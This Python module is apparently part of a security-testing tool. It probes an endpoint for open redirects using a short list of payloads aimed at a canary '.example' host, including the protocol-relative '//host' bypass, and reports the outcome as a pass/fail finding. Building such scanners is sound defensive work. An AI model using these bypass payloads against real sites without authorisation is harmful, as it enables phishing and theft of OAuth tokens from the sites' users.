"""Attack: Open Redirect. An endpoint takes a URL/next/return parameter and
redirects the browser to it without validating the destination, so an attacker
sends a link on the trusted domain that bounces the victim to an attacker site —
phishing, or stealing an OAuth token/code from the redirect.

Active: runs only with a `target.open_redirect` config. `redirects_offsite` is a
pure function (tested); `run` sends the payloads, including the protocol-relative
`//host` form that naive "must start with /" checks miss.
"""
from __future__ import annotations

import urllib.parse

from ..attack import Attack, Finding, register

# A sentinel host that is obviously not the target; a redirect landing here proves
# the parameter controls an off-site destination.
EVIL_HOST = "nissayon-redirect-canary.example"

REDIRECT_PAYLOADS = [
    f"https://{EVIL_HOST}/",   # absolute
    f"//{EVIL_HOST}/",         # protocol-relative — the classic bypass
    f"https:/{EVIL_HOST}",     # missing slash, some parsers still follow
]

_REDIRECTS = {301, 302, 303, 307, 308}


def redirects_offsite(status, location, evil_host=EVIL_HOST) -> tuple[bool, str]:
    """Pure: does this response redirect to the attacker host? Only a 3xx whose
    Location resolves to evil_host counts. A relative Location (same site) or no
    redirect is safe. Protocol-relative `//host` resolves to that host, which is
    exactly the bypass we want to catch."""
    if status not in _REDIRECTS:
        return False, f"no redirect (status {status})"
    loc = (location or "").strip()
    if not loc:
        return False, "redirect without a Location header"
    # Parse host even for protocol-relative values (prefix '//' so urlparse sees a netloc).
    to_parse = loc if "//" in loc[:8] else "//" + loc
    host = (urllib.parse.urlparse(to_parse).hostname or "").lower()
    if host == evil_host:
        return True, f"redirects off-site to the attacker host (Location: {location!r}) — open redirect"
    return False, f"redirect stays on-site (Location: {location!r})"


@register
class OpenRedirectAttack(Attack):
    name = "open_redirect"

    def run(self, target) -> list[Finding]:
        cfg = getattr(target, "open_redirect", None)
        if not cfg:
            return []

        param = cfg.get("param", "redirect")
        for payload in REDIRECT_PAYLOADS:
            query = urllib.parse.urlencode({param: payload})
            sep = "&" if "?" in cfg["path"] else "?"
            resp = target.get(f"{cfg['path']}{sep}{query}")
            offsite, reason = redirects_offsite(resp.status, resp.header("location"))
            if offsite:
                return [Finding("open_redirect", f"{cfg['path']} [{param}]", "medium",
                                passed=False, defense_id="open_redirect", detail=f"{reason}; payload {payload!r}")]
        return [Finding("open_redirect", f"{cfg['path']} [{param}]", "medium",
                        passed=True, defense_id="open_redirect", detail="no payload produced an off-site redirect")]
